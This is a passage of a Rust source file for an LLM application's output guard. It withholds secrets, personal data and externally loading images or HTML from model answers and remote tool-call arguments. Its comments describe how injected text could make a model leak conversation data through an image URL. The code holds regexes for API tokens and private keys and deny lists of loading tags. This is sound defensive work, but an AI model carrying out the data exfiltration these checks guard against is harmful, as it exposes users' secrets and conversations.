//! Guards on answers: secrets and personal data the model wrote are
//! withheld before the answer leaves (`[llm] answer_guard`).
//!
//! Personal data counts only where requests are redacted: the model got
//! placeholders, so a real e-mail address or IBAN in its answer did not come
//! from the caller (the values put back into placeholders are not checked).
//! Secrets are private keys, tokens of well-known services, JSON web tokens
//! and the API keys of `[llm.models]` (also those kept in the secret store
//! under `llm.models.<name>.api_key`, at their current value).
//!
//! Images the answer would make a frontend load are withheld too
//! (`[WITHHELD_IMAGE]`): a Markdown image (`![…](…)`, also by reference,
//! and an inline one CommonMark would read as a reference), and HTML that
//! loads from another host (`src`, `srcset`, `poster`, `background`,
//! `data`, `attributionsrc`, `ping`, `formaction`, `href` other than on links, CSS `url()` in `style` and in any
//! other attribute such as SVG `filter`, `fill` or `mask`, event handlers,
//! and elements such as `<script>`, `<style>`, `<iframe>`, `<object>`,
//! `<link>`, `<meta>`). With an image in the answer, reference definitions
//! to another host are withheld too. Text that steers the model
//! (a document, a tool result) could otherwise have it put conversation
//! data into an image URL, which leaves as soon as the answer is rendered.
//! Links (`[x](…)`, `<a href>`, autolinks, bare URLs) are not judged: data
//! in their URL leaves only on a click, or when a frontend unfurls or
//! prefetches them; placeholders in them are never put back
//! ([`Redaction::restore`](crate::pii::Redaction::restore)).
//! Targets are judged as a renderer reads them (character references such
//! as `&#58;`, with any number of leading zeros, and Markdown escapes
//! decoded; a reference CommonMark and HTML read differently makes the
//! target unreadable); an image or tag that cannot be read whole is
//! withheld (also a tag with a quoted value across lines: a renderer may
//! end the HTML block inside it and go on in Markdown), and what is left is checked again until nothing is found. A
//! tag the answer ends in without its `>` is judged as if closed at the end
//! (a renderer closes it with its own markup) and withheld to the end if it
//! loads something or a quote in it is still open; in a JSON answer (or tool arguments), whose
//! strings an application may join, a string that ends inside one is withheld from where it
//! begins, and the strings are also read joined in the order they are written (an image or
//! definition across strings is withheld in each; with a `!` or image in one string, reference
//! definitions to other hosts in any string go). In streams, an image, tag or link still open is
//! held back, and past 4 KiB goes out defused (`\![`, `&lt;img`), so its
//! pieces never join again.
//!
//! Relative sources and hosts of `[llm] image_hosts` stay. A relative image
//! is fetched from the application itself, with the viewer's cookies: an
//! endpoint that changes state on `GET`, or redirects to any URL, can be
//! reached that way, so keep such endpoints off `GET`.
//!
//! The same guard checks the arguments of agent tool calls that leave the
//! application (remote MCP tools, remote A2A agents) before they are sent:
//! `redact` withholds the leak in the argument, `block` refuses the call.

use std::ops::Range;

use phurax_core::{Error, Result};
use regex::Regex;
use serde::Deserialize;
use serde_json::Value;

use crate::markup;
use crate::pii::Redactor;

/// What happens to an answer with a leak.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum AnswerGuard {
    /// Leaks are replaced by `[WITHHELD_<KIND>]` (default).
    #[default]
    Redact,
    /// The answer is refused with an error.
    Block,
    /// Answers are not checked.
    Off,
}

/// Finds leaks in answers.
pub(crate) struct Leaks {
    pub(crate) mode: AnswerGuard,
    secrets: Vec<(&'static str, Regex)>,
    /// Values of the application's own keys.
    own: Vec<String>,
    /// The secret store and the names of keys in it (read when a text is
    /// checked, so rotated keys count).
    stored: Option<(phurax_core::Secrets, Vec<String>)>,
    /// Hosts images may load from (`*`: any).
    image_hosts: Vec<String>,
}

/// Shorter key values would match ordinary words.
const MIN_KEY: usize = 12;

/// HTML elements that load or run something whatever their attributes
/// say: withheld whole.
const DENIED_TAGS: [&str; 16] = [
    "script",
    "style",
    "iframe",
    "frame",
    "frameset",
    "object",
    "embed",
    "applet",
    "meta",
    "base",
    "link",
    "portal",
    "set",
    "animate",
    "animatemotion",
    "animatetransform",
];

/// HTML attributes whose value is a URL the browser loads by itself, or
/// sends data to (`attributionsrc` on load; `ping`, `formaction`, `action`
/// on a click besides the link itself).
const LOADING_ATTRS: [&str; 18] = [
    "src",
    "lowsrc",
    "dynsrc",
    "poster",
    "background",
    "data",
    "xlink:href",
    "manifest",
    "codebase",
    "icon",
    "attributionsrc",
    "longdesc",
    "ping",
    "formaction",
    "action",
    "archive",
    "classid",
    "profile",
];

/// CSS that loads something (or could, through an escape).
const LOADING_CSS: [&str; 12] = [
    "url(",
    "image(",
    "image-set(",
    "src(",
    "cross-fade(",
    "element(",
    "paint(",
    "expression(",
    "@import",
    "\\",
    "behavior",
    "binding",
];

/// A secret is at most this long, except private keys (kept whole from
/// `-----BEGIN`): text this close to the end of a stream waits.
pub(crate) const MAX_LEAK: usize = 48;

const SECRETS: [(&str, &str); 10] = [
    (
        "PRIVATE_KEY",
        r"-----BEGIN [A-Z ]*PRIVATE KEY(?: BLOCK)?-----(?s:.*?)(?:-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----|\z)",
    ),
    ("AWS_KEY", r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b"),
    (
        "GITHUB_TOKEN",
        r"\b(?:gh[pousr]_[A-Za-z0-9]{36,}|github_pat_[A-Za-z0-9_]{22,})",
    ),
    ("ANTHROPIC_KEY", r"\bsk-ant-[A-Za-z0-9_-]{20,}"),
    ("OPENAI_KEY", r"\bsk-(?:proj-|svcacct-)?[A-Za-z0-9_-]{20,}"),
    ("SLACK_TOKEN", r"\bxox[abprs]-[A-Za-z0-9-]{10,}"),
    ("GOOGLE_KEY", r"\bAIza[0-9A-Za-z_-]{35}"),
    ("STRIPE_KEY", r"\b[rs]k_live_[0-9A-Za-z]{20,}"),
    (
        "JWT",
        r"\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}",
    ),
    (
        "CONNECTION_STRING",
        r"\b[a-z][a-z0-9+.-]*://[^\s:/@]+:[^\s/@]+@[^\s/]+",
    ),
];

impl Leaks {
    pub(crate) fn new(mode: AnswerGuard, own: Vec<String>) -> Self {
        Self {
            mode,
            secrets: SECRETS
                .iter()
                .map(|(label, p)| (*label, Regex::new(p).expect("built-in pattern")))
                .collect(),
            own: own.into_iter().filter(|k| k.len() >= MIN_KEY).collect(),
            stored: None,
            image_hosts: Vec::new(),
        }
    }

    /// Also withholds the current values of these keys of the secret store.
    pub(crate) fn with_stored(mut self, secrets: phurax_core::Secrets, keys: Vec<String>) -> Self {
        self.stored = Some((secrets, keys));
        self
    }

    /// Hosts images in answers may load from (`*`: any).
    pub(crate) fn with_image_hosts(mut self, hosts: Vec<String>) -> Self {
        self.image_hosts = hosts
            .into_iter()
            .map(|h| h.trim().to_ascii_lowercase())
            .collect();
        self
    }

    /// The application's keys: configured, and their current values in the
    /// secret store.
    fn own_keys(&self) -> Vec<String> {
        let mut keys = self.own.clone();
        if let Some((secrets, names)) = &self.stored {
            for name in names {
                if let Some(v) = secrets.get(name) {
                    let v = v.expose();
                    if v.len() >= MIN_KEY && !keys.iter().any(|k| k == v) {
                        keys.push(v.to_string());
                    }
                }
            }
        }
        keys
    }

    /// Whether an image may load from `target` (as written in the answer),
    /// however a frontend reads it: with character references (`&#58;`)
    /// and, in Markdown, backslash escapes decoded. A target with a
    /// reference this guard cannot read is not allowed.
    fn target_allowed(&self, target: &str, markdown: bool) -> bool {
        if self.image_hosts.iter().any(|h| h == "*") {
            return true;
        }
        markup::readings(target, markdown)
            .is_some_and(|all| all.iter().all(|t| self.image_allowed(t)))
    }

    /// Whether an image may load from `target` (one reading of it).
    fn image_allowed(&self, target: &str) -> bool {
        if self.image_hosts.iter().any(|h| h == "*") {
            return true;
        }
        let target = target.trim();
        // A line break in a target: a renderer may drop it, together with
        // what begins the next line (a block quote marker, indentation).
        if target.contains(['\n', '\r']) {
            return false;
        }
        // A URL parser drops every tab (`data:image/\tsvg+xml` is SVG).
        let lower = target.replace('\t', "").to_ascii_lowercase();
        if lower.starts_with("data:image/") && !lower.starts_with("data:image/svg") {
            return true;
        }
        // Read against a page served over https and over http: `https:x`
        // is relative on the one and absolute on the other.
        ["https://relative.invalid/", "http://relative.invalid/"]
            .iter()
            .all(|base| {
                let Ok(base) = phurax_client::reqwest::Url::parse(base) else {
                    return false;
                };
                let Ok(url) = base.join(target) else {
                    return false;
                };
                // A user name or password: `host,@other` or `host\u{a0}@other`
                // is read with another host than a looser split shows.
                if !matches!(url.scheme(), "http" | "https")
                    || !url.username().is_empty()
                    || url.password().is_some()
                {
                    return false;
                }
                match url.host_str() {
                    Some("relative.invalid") => !lower.contains("relative.invalid"),
                    Some(host) => self.image_hosts.iter().any(|h| h == host),
                    None => false,
                }
            })
    }

    /// Images and other HTML that would load something from a source that
    /// is not allowed, merged where they overlap. Fails closed per
    /// construct: an image or tag this guard cannot read whole (within the
    /// reading budget, or because a renderer might read it otherwise) is
    /// withheld, at least its opening `![` or `<name`, which is all a
    /// renderer needs to see no image there.
    fn images(&self, text: &str, before: Before) -> Vec<Range<usize>> {
        let b = text.as_bytes();
        let mut found = Vec::new();
        let mut budget = markup::Budget::for_text(text);
        let mut i = 0;
        while let Some(off) = text[i..].find("![") {
            let start = i + off;
            i = start + 2;
            if markup::escaped(text, start) {
                continue;
            }
            match markup::md_image(text, start, &mut budget) {
                markup::Parse::Done(image) => {
                    // After a definition to another host went out, any
                    // image may be read as a reference to it.
                    let allowed = !image.ambiguous
                        && !before.definition
                        && image
                            .target
                            .as_deref()
                            .is_some_and(|t| self.target_allowed(t, true));
                    if !allowed {
                        found.push(start..image.end);
                    }
                }
                // `![ref]` (or `![ref][`, `![ref](…`) at the end of the
                // text is a reference image, and a stream still holding it
                // keeps it back anyway: the `![` goes.
                markup::Parse::Open | markup::Parse::Unread => found.push(start..start + 2),
            }
        }
        // With an image in the text, a reference definition to a source
        // that is not allowed goes too: a renderer may read an image as a
        // reference to it where this guard reads something else.
        if before.image || text.contains("![") {
            for (at, _) in text.match_indices("]:") {
                match markup::definition(text, at + 1, &mut budget) {
                    markup::Parse::Done((end, target)) => {
                        if !self.target_allowed(&target, true) {
                            found.push(at..end);
                        }
                    }
                    // The text ends in its target.
                    markup::Parse::Open => {
                        let (s, angle) = markup::definition_start(text, at + 1);
                        if angle || !self.target_allowed(&text[s..], true) {
                            found.push(at..text.len());
                        }
                    }
                    markup::Parse::Unread => found.push(at..at + 2),
                }
            }
        }
        let mut i = 0;
        while let Some(off) = text[i..].find('<') {
            let start = i + off;
            i = start + 1;
            // `</div …>`, `<!-- … -->`, `<? … ?>` load nothing on their
            // own, but after a tag whose `>` a renderer dropped (a
            // reference definition) the browser reads them as its rest:
            // their attributes are judged like a tag's.
            // A value across lines or a block quote may shift their
            // quotes as for a start tag.
            if markup::markup_start(text, start) {
                let any_host = self.image_hosts.iter().any(|h| h == "*");
                match markup::tag(text, start, &mut budget) {
                    markup::Parse::Done(tag) => {
                        if !self.tag_allowed(&tag)
                            || (!any_host
                                && (tag.multiline_value
                                    || markup::quote_marker_inside(text, start..tag.end)))
                        {
                            found.push(start..tag.end);
                        }
                    }
                    markup::Parse::Open => {
                        let closed = format!("{}>", &text[start..]);
                        let allowed = matches!(
                            markup::tag(&closed, 0, &mut budget),
                            markup::Parse::Done(tag) if self.tag_allowed(&tag)
                                && (any_host
                                    || !(tag.multiline_value
                                        || markup::quote_marker_inside(text, start..text.len())))
                        );
                        if !allowed {
                            found.push(start..text.len());
                        }
                    }
                    markup::Parse::Unread => found.push(start..start + 2),
                }
                continue;
            }
            if !markup::tag_start(text, start) {
                continue;
            }
            match markup::tag(text, start, &mut budget) {
                markup::Parse::Done(tag) => {
                    // In a block quote a renderer takes the `>` at the
                    // start of a line away, and a value across lines may
                    // end in Markdown: the tag may read otherwise.
                    if !self.tag_allowed(&tag)
                        || (!self.image_hosts.iter().any(|h| h == "*")
                            && (tag.multiline_value
                                || markup::quote_marker_inside(text, start..tag.end)))
                    {
                        found.push(start..tag.end);
                    }
                }
                // A tag the text ends in without its `>`: a renderer that
                // passes it on as HTML closes it with its own markup (the
                // `<p>` of the next paragraph). Judged as if closed at the
                // end; one that cannot be closed there (a quote still open)
                // goes. To the end: a stream holds it, it may go on.
                markup::Parse::Open => {
                    let closed = format!("{}>", &text[start..]);
                    let allowed = match markup::tag(&closed, 0, &mut budget) {
                        markup::Parse::Done(tag) => {
                            self.tag_allowed(&tag)
                                && (self.image_hosts.iter().any(|h| h == "*")
                                    || !(tag.multiline_value
                                        || markup::quote_marker_inside(text, start..text.len())))
                        }
                        markup::Parse::Open | markup::Parse::Unread => false,
                    };
                    if !allowed {
                        found.push(start..text.len());
                    }
                }
                markup::Parse::Unread => {
                    let name = b[start + 1..]
                        .iter()
                        .take_while(|c| c.is_ascii_alphanumeric())
                        .count();
                    found.push(start..start + 1 + name);
                }
            }
        }
        found.sort_by_key(|r| r.start);
        let mut merged: Vec<Range<usize>> = Vec::new();
        for r in found {
            match merged.last_mut() {
                Some(last) if r.start < last.end => last.end = last.end.max(r.end),
                _ => merged.push(r),
            }
        }
        merged
    }

    /// Whether an HTML tag loads nothing from a source that is not allowed
    /// (`src`, `poster`, `srcset`, `href` other than on links, CSS in
    /// `style`, event handlers, elements such as `<script>`).
    fn tag_allowed(&self, tag: &markup::Tag) -> bool {
        if self.image_hosts.iter().any(|h| h == "*") {
            return true;
        }
        if DENIED_TAGS.contains(&tag.name.as_str()) {
            return false;
        }
        let mut source = false;
        for (name, value) in &tag.attrs {
            let ok = if name.starts_with("on") {
                false
            } else if matches!(name.as_str(), "ping" | "attributionsrc" | "archive") {
                // Lists of URLs, apart by spaces.
                markup::readings(value, false).is_some_and(|all| {
                    all.iter()
                        .all(|list| list.split_ascii_whitespace().all(|u| self.image_allowed(u)))
                })
            } else if LOADING_ATTRS.contains(&name.as_str())
                || (name == "href" && !matches!(tag.name.as_str(), "a" | "area"))
            {
                source |= matches!(name.as_str(), "src" | "href" | "xlink:href");
                self.target_allowed(value, false)
            } else if name == "srcset" || name == "imagesrcset" {
                source = true;
                markup::readings(value, false).is_some_and(|all| {
                    all.iter().all(|set| {
                        markup::srcset_urls(set)
                            .into_iter()
                            .all(|url| url.is_empty() || self.image_allowed(url))
                    })
                })
            } else if name == "style" {
                markup::readings(value, false).is_some_and(|all| {
                    all.iter().all(|css| {
                        let css = css.to_ascii_lowercase();
                        !LOADING_CSS.iter().any(|p| css.contains(p))
                    })
                })
            } else if name == "href" {
                // A link (`<a>`, `<area>`).
                true
            } else {
                // SVG presentation attributes (`filter`, `mask`,
                // `clip-path`, `fill`, `stroke`, `marker-*`, `cursor`...)
                // are CSS values: a `url()` in any attribute is a source.
                self.css_value_allowed(value)
            };
            if !ok {
                return false;
            }
        }
        // An image without a source this guard can see.
        source || !matches!(tag.name.as_str(), "img" | "image")
    }

    /// Whether an attribute value read as CSS loads nothing from a source
    /// that is not allowed: each `url(…)` is judged as an image source;
    /// other loading functions and CSS escapes next to a `(` are not
    /// allowed.
    fn css_value_allowed(&self, value: &str) -> bool {
        let Some(all) = markup::readings(value, false) else {
            return false;
        };
        all.iter().all(|css| {
            let lower = css.to_ascii_lowercase();
            if !lower.contains('(') {
                return true;
            }
            if lower.contains('\\')
                || LOADING_CSS
                    .iter()
                    .filter(|p| p.ends_with('(') && **p != "url(")
                    .any(|p| lower.contains(p))
            {
                return false;
            }
            lower.match_indices("url(").all(|(at, _)| {
                let rest = css[at + 4..].trim_start();
                let target = match rest.chars().next() {
                    Some(q @ ('"' | '\'')) => rest[1..].split(q).next(),
                    _ => rest.split(')').next(),
                };
                target.is_some_and(|t| self.image_allowed(t.trim()))
            })
        })
    }

    pub(crate) fn on(&self) -> bool {
        self.mode != AnswerGuard::Off
    }

    /// Leaks in a text, by position, with their kind.
    #[cfg(test)]
    pub(crate) fn find(
        &self,
        text: &str,
        personal: Option<&Redactor>,
    ) -> Vec<(Range<usize>, String)> {
        self.find_after(text, personal, Before::default())
    }

    /// [`find`](Self::find) for a piece of a stream, knowing what earlier
    /// pieces held: an image (reference definitions to other hosts are
    /// withheld, as in a whole answer with an image), or a definition to
    /// another host that went out (every later image is withheld).
    pub(crate) fn find_after(
        &self,
        text: &str,
        personal: Option<&Redactor>,
        before: Before,
    ) -> Vec<(Range<usize>, String)> {
        let mut found: Vec<(Range<usize>, String)> = Vec::new();
        let mut add = |r: Range<usize>, label: &str| found.push((r, label.to_string()));
        // Images first: a whole image goes, whatever it carries.
        for r in self.images(text, before) {
            add(r, "IMAGE");
        }
        for key in self.own_keys() {
            for (i, _) in text.match_indices(key.as_str()) {
                add(i..i + key.len(), "SECRET");
            }
        }
        for (label, pattern) in &self.secrets {
            for m in pattern.find_iter(text) {
                add(m.range(), label);
            }
        }
        if let Some(personal) = personal {
            for (r, label) in personal.find(text) {
                add(r, &label);
            }
        }
        // A `!` right before a leak goes with it: `![WITHHELD_…]` would be
        // an image (a reference to a definition of that name).
        for (r, _) in &mut found {
            if r.start > 0 && text.as_bytes()[r.start - 1] == b'!' {
                r.start -= 1;
            }
        }
        // Overlapping leaks are withheld as one, under the kind of the
        // first (images were added first): none is left half in the text.
        found.sort_by_key(|(r, _)| r.start);
        let mut merged: Vec<(Range<usize>, String)> = Vec::new();
        for (r, label) in found {
            match merged.last_mut() {
                Some((last, _)) if r.start < last.end => last.end = last.end.max(r.end),
                _ => merged.push((r, label)),
            }
        }
        merged
    }

    /// The text with leaks replaced, and their kinds. Taking text out can
    /// change how the rest reads (a quote or `>` that went with an image
    /// may have kept a tag open): the result is checked again until nothing
    /// is found, and after a few rounds defused whole.
    pub(crate) fn redact(&self, text: &str, personal: Option<&Redactor>) -> (String, Vec<String>) {
        self.redact_after(text, personal, Before::default())
    }

    /// [`redact`](Self::redact) knowing what the text may be joined with
    /// (see [`find_after`](Self::find_after)).
    fn redact_after(
        &self,
        text: &str,
        personal: Option<&Redactor>,
        before: Before,
    ) -> (String, Vec<String>) {
        let (mut out, mut kinds) = self.redact_once(text, personal, before);
        if kinds.is_empty() {
            return (out, kinds);
        }
        for round in 0.. {
            let (next, more) = self.redact_once(&out, personal, before);
            if more.is_empty() {
                break;
            }
            kinds.extend(more);
            out = if round < 8 {
                next
            } else {
                self.redact_once(&markup::defuse_all(&next), personal, before)
                    .0
            };
            if round >= 8 {
                break;
            }
        }
        (out, kinds)
    }

    fn redact_once(
        &self,
        text: &str,
        personal: Option<&Redactor>,
        before: Before,
    ) -> (String, Vec<String>) {
        let found = self.find_after(text, personal, before);
        if found.is_empty() {
            return (text.to_string(), Vec::new());
        }
        let mut out = String::with_capacity(text.len());
        let mut last = 0;
        let mut kinds = Vec::new();
        for (r, label) in found {
            out.push_str(&text[last..r.start]);
            out.push_str(&format!("[WITHHELD_{label}]"));
            last = r.end;
            kinds.push(label);
        }
        out.push_str(&text[last..]);
        (out, kinds)
    }

    /// Checks a whole answer: the text to send, or the error that refuses
    /// it. Logs and counts what was found, never the values.
    pub(crate) fn check(
        &self,
        text: &str,
        personal: Option<&Redactor>,
        model: &str,
    ) -> (Result<String>, usize) {
        if !self.on() {
            return (Ok(text.to_string()), 0);
        }
        let (clean, kinds) = self.redact(text, personal);
        let (verdict, n) = self.judge(&kinds, model);
        (verdict.map(|()| clean), n)
    }

    /// Checks a whole answer given as JSON (structured output) the way the
    /// application reads it: every string, object key and number of the
    /// decoded value. The JSON text hides what its decoding gives back
    /// (`\u003c` is `<`, an escaped quote ends no attribute value), so the
    /// text check alone does not hold for it. The application may join its
    /// strings, so a string that ends inside an image, tag or link is
    /// withheld from where that begins (see `redact_piece`). Leaks are
    /// replaced in place; with `block` the answer is refused. Logs and counts like
    /// [`check`](Self::check).
    pub(crate) fn check_json(
        &self,
        value: &mut Value,
        personal: Option<&Redactor>,
        model: &str,
    ) -> (Result<()>, usize) {
        if !self.on() {
            return (Ok(()), 0);
        }
        let mut kinds = Vec::new();
        self.redact_json(value, personal, &mut kinds);
        self.judge(&kinds, model)
    }

    /// Logs and counts the leaks of an answer; with `block` the error that
    /// refuses it.
    fn judge(&self, kinds: &[String], model: &str) -> (Result<()>, usize) {
        if kinds.is_empty() {
            return (Ok(()), 0);
        }
        for kind in kinds {
            metrics::counter!("llm_answer_leaks_total", "kind" => kind.clone(), "model" => model.to_string())
                .increment(1);
        }
        tracing::warn!(model, ?kinds, mode = ?self.mode, "a model answer contained secrets or personal data");
        let n = kinds.len();
        match self.mode {
            AnswerGuard::Block => (
                Err(Error::internal(anyhow::anyhow!(
                    "the answer of LLM model `{model}` was withheld: it contained {} \
                     ([llm] answer_guard = \"block\")",
                    kinds.join(", ")
                ))),
                n,
            ),
            _ => (Ok(()), n),
        }
    }

    /// Checks the arguments of a tool call that leaves the application
    /// (`tool`: its model-facing name). Leaks in string values, keys and numbers are
    /// replaced in place; with `block` the call is refused: `Err` with the
    /// kinds found. Logs and counts the kinds, never the values.
    pub(crate) fn check_args(
        &self,
        args: &mut Value,
        personal: Option<&Redactor>,
        tool: &str,
    ) -> std::result::Result<(), Vec<String>> {
        if !self.on() {
            return Ok(());
        }
        let mut kinds = Vec::new();
        self.redact_json(args, personal, &mut kinds);
        if kinds.is_empty() {
            return Ok(());
        }
        for kind in &kinds {
            metrics::counter!("llm_tool_argument_leaks_total", "kind" => kind.clone(), "tool" => tool.to_string())
                .increment(1);
        }
        tracing::warn!(tool, ?kinds, mode = ?self.mode,
            "the arguments of a call to a remote tool contained secrets or personal data");
        match self.mode {
            AnswerGuard::Block => Err(kinds),
            _ => Ok(()),
        }
    }

    /// Withholds leaks in every string and key of a JSON value, without
    /// logging (for what a frontend is shown of an agent's steps).
    pub(crate) fn redact_value(&self, value: &mut Value, personal: Option<&Redactor>) {
        if self.on() {
            self.redact_json(value, personal, &mut Vec::new());
        }
    }

    /// Withholds leaks in a text, without logging (see
    /// [`redact_value`](Self::redact_value)).
    pub(crate) fn redact_text(&self, text: String, personal: Option<&Redactor>) -> String {
        if self.on() {
            self.redact(&text, personal).0
        } else {
            text
        }
    }

    /// Withholds leaks in every string, key and number of a JSON value, as
    /// the application may read it: string by string (see
    /// [`redact_piece`](Self::redact_piece)), knowing what the others hold
    /// (an image or a `!` one may end in, a reference definition to another
    /// host), and with the strings joined in the order they are written,
    /// where an image or definition across strings is withheld in each
    /// (`"Hello!"`, `"[r]"`, and `"[r]: https://…"` make an image).
    fn redact_json(&self, value: &mut Value, personal: Option<&Redactor>, kinds: &mut Vec<String>) {
        let before = {
            let mut pieces = Vec::new();
            json_pieces(value, &mut pieces);
            self.joined_context(&pieces)
        };
        self.redact_json_pieces(value, personal, before, kinds);
        self.redact_joined(value, before, kinds);
    }

    /// What the strings of a JSON value may give each other once joined,
    /// in any order: an image (one holds `![` or ends in `!`, which a
    /// string beginning with `[` makes one), and a reference definition to
    /// a source images may not load from (in one string, or across strings
    /// in the order they are written).
    fn joined_context(&self, pieces: &[String]) -> Before {
        Before {
            image: pieces.iter().any(|p| p.contains("![") || p.ends_with('!')),
            definition: pieces.iter().any(|p| self.denied_definition(p))
                || self.denied_definition(&pieces.concat()),
        }
    }

    /// Whether `text` holds a reference definition to a source images may
    /// not load from (or one this guard cannot read).
    fn denied_definition(&self, text: &str) -> bool {
        let mut budget = markup::Budget::for_text(text);
        text.match_indices("]:").any(|(at, _)| {
            match markup::definition(text, at + 1, &mut budget) {
                markup::Parse::Done((_, target)) => !self.target_allowed(&target, true),
                markup::Parse::Open => {
                    let (s, angle) = markup::definition_start(text, at + 1);
                    angle || !self.target_allowed(&text[s..], true)
                }
                markup::Parse::Unread => true,
            }
        })
    }

    /// The strings of a JSON value joined in the order they are written:
    /// an image, tag or definition that spans strings (and that a string
    /// alone does not show) is withheld in each of them. A reference image
    /// (`!` + `[r]`) counts only with a definition to another host in the
    /// value: without one it is text. Read again until nothing is found,
    /// and after a few rounds every string is defused whole.
    fn redact_joined(&self, value: &mut Value, before: Before, kinds: &mut Vec<String>) {
        for round in 0..=8 {
            let mut pieces = Vec::new();
            json_pieces(value, &mut pieces);
            if pieces.len() < 2 {
                return;
            }
            let joined = pieces.concat();
            let mut spans = Vec::with_capacity(pieces.len());
            let mut at = 0;
            for p in &pieces {
                spans.push(at..at + p.len());
                at += p.len();
            }
            let mut budget = markup::Budget::for_text(&joined);
            let found: Vec<Range<usize>> = self
                .images(&joined, before)
                .into_iter()
                .filter(|r| spans.iter().any(|s| r.start < s.start && s.start < r.end))
                .filter(|r| {
                    before.definition || !markup::reference_image(&joined, r.start, &mut budget)
                })
                .collect();
            if found.is_empty() {
                return;
            }
            let mut cuts: Vec<Vec<Range<usize>>> = vec![Vec::new(); pieces.len()];
            for r in &found {
                kinds.push("IMAGE".into());
                for (i, s) in spans.iter().enumerate() {
                    let (a, b) = (r.start.max(s.start), r.end.min(s.end));
                    if a < b {
                        cuts[i].push(a - s.start..b - s.start);
                    }
                }
            }
            let mut next = 0;
            json_rewrite(value, &mut next, &mut |i, text| {
                if round == 8 {
                    return Some(markup::defuse_all(text));
                }
                let mut cut = std::mem::take(&mut cuts[i]);
                if cut.is_empty() {
                    return None;
                }
                cut.sort_by_key(|r| r.start);
                let mut out = String::with_capacity(text.len());
                let mut last = 0;
                for r in cut {
                    if r.end <= last {
                        continue;
                    }
                    let start = r.start.max(last);
                    out.push_str(&text[last..start]);
                    out.push_str("[WITHHELD_IMAGE]");
                    last = r.end;
                }
                out.push_str(&text[last..]);
                Some(out)
            });
        }
    }

    /// A string of a JSON value, withheld like a text and then at its
    /// edges, because the application may join it with the next one: one
    /// that ends inside an image, tag, link or definition (`<video`, the
    /// next string `poster=…>`) loses everything from where that begins,
    /// as a stream holds it back; one that begins with a link that, after
    /// a string ending in `!`, reads as an image to another host loses that
    /// link (a reference `[r]` too, when the value has a definition to
    /// another host). `before`: what the other strings hold (see
    /// [`joined_context`](Self::joined_context)).
    fn redact_piece(
        &self,
        text: &str,
        personal: Option<&Redactor>,
        before: Before,
    ) -> (String, Vec<String>) {
        let (mut out, mut kinds) = self.redact_after(text, personal, before);
        if let Some((start, defuse)) = markup::open_construct(&out) {
            // A last `!` or `]` alone stays (ordinary text); the link it
            // could become part of is judged in the next string.
            let harmless = defuse == markup::Defuse::Wait
                && start + 1 == out.len()
                && matches!(out.as_bytes()[start], b'!' | b']');
            if !harmless {
                out.replace_range(start.., "[WITHHELD_IMAGE]");
                kinds.push("IMAGE".into());
            }
        }
        if out.starts_with('[') {
            let joined = format!("!{out}");
            if let Some((r, _)) =
                self.find_after(&joined, personal, before)
                    .into_iter()
                    .find(|(r, label)| {
                        r.start == 0
                            && label == "IMAGE"
                            && (before.definition
                                || joined[..r.end].contains("](")
                                || joined[..r.end].contains("]["))
                    })
            {
                out.replace_range(..r.end - 1, "[WITHHELD_IMAGE]");
                kinds.push("IMAGE".into());
            }
        }
        (out, kinds)
    }

    fn redact_json_pieces(
        &self,
        value: &mut Value,
        personal: Option<&Redactor>,
        before: Before,
        kinds: &mut Vec<String>,
    ) {
        match value {
            Value::String(s) => {
                let (clean, found) = self.redact_piece(s, personal, before);
                if !found.is_empty() {
                    *s = clean;
                    kinds.extend(found);
                }
            }
            Value::Array(items) => {
                for item in items {
                    self.redact_json_pieces(item, personal, before, kinds);
                }
            }
            Value::Object(map) => {
                for (key, mut item) in std::mem::take(map) {
                    self.redact_json_pieces(&mut item, personal, before, kinds);
                    let (key, found) = self.redact_piece(&key, personal, before);
                    kinds.extend(found);
                    map.insert(key, item);
                }
            }
            // A card or phone number may be written as a JSON number: it
            // is read as its digits, and withheld as a string.
            Value::Number(n) => {
                let digits = n.to_string();
                let (clean, found) = self.redact(&digits, personal);
                if !found.is_empty() {
                    *value = Value::String(clean);
                    kinds.extend(found);
                }
            }
            _ => {}
        }
    }

    /// Where text of a stream can go out: before anything that may still
    /// become a leak (the last `MAX_LEAK` bytes, or as many as the longest
    /// of the application's keys or of a value of `personal`'s own patterns
    /// that spans whitespace, a word still being written, a private key not
    /// yet ended).
    pub(crate) fn safe_cut(&self, held: &str, personal: Option<&Redactor>) -> usize {
        let longest = self
            .own_keys()
            .iter()
            .map(String::len)
            .max()
            .unwrap_or(0)
            .max(personal.map_or(0, Redactor::hold));
        let mut cut = held.len().saturating_sub(MAX_LEAK.max(longest));
        let word = held.rfind(char::is_whitespace).map_or(0, |w| w + 1);
        if held.len() - word < 8192 {
            // A word of up to 8 KiB waits whole (tokens have no spaces).
            cut = cut.min(word);
        } else {
            // A longer word goes out in part: never through a token that
            // may be a JWT or a connection string, whose patterns only
            // match it whole.
            while !held.is_char_boundary(cut) {
                cut -= 1;
            }
            cut = token_start(held, cut).max(word);
        }
        if let Some(begin) = held.rfind("-----BEGIN")
            && !held[begin..].contains("-----END")
        {
            cut = cut.min(begin);
        }
        // An image, tag or link not yet complete waits, so it is judged
        // whole (`markup::neutralise_long` defuses one that grows too long).
        if let Some((begin, _)) = markup::open_construct(held) {
            cut = cut.min(begin);
        }
        // Nor is a complete image or tag cut in two: withholding a leak in
        // its second piece could move where it ends (F-020).
        while !held.is_char_boundary(cut) {
            cut -= 1;
        }
        if let Some(begin) = markup::construct_across(held, cut) {
            cut = begin;
        }
        while !held.is_char_boundary(cut) {
            cut -= 1;
        }
        cut
    }
}

/// The strings and object keys of a JSON value, in the order they are
/// written (a key before its value).
fn json_pieces(value: &Value, out: &mut Vec<String>) {
    match value {
        Value::String(s) => out.push(s.clone()),
        Value::Array(items) => items.iter().for_each(|v| json_pieces(v, out)),
        Value::Object(map) => {
            for (key, item) in map {
                out.push(key.clone());
                json_pieces(item, out);
            }
        }
        _ => {}
    }
}

/// Replaces the strings and keys of a JSON value (numbered as
/// [`json_pieces`] lists them, from `next`) for which `with` gives a new
/// text.
fn json_rewrite(
    value: &mut Value,
    next: &mut usize,
    with: &mut dyn FnMut(usize, &str) -> Option<String>,
) {
    match value {
        Value::String(s) => {
            if let Some(new) = with(*next, s) {
                *s = new;
            }
            *next += 1;
        }
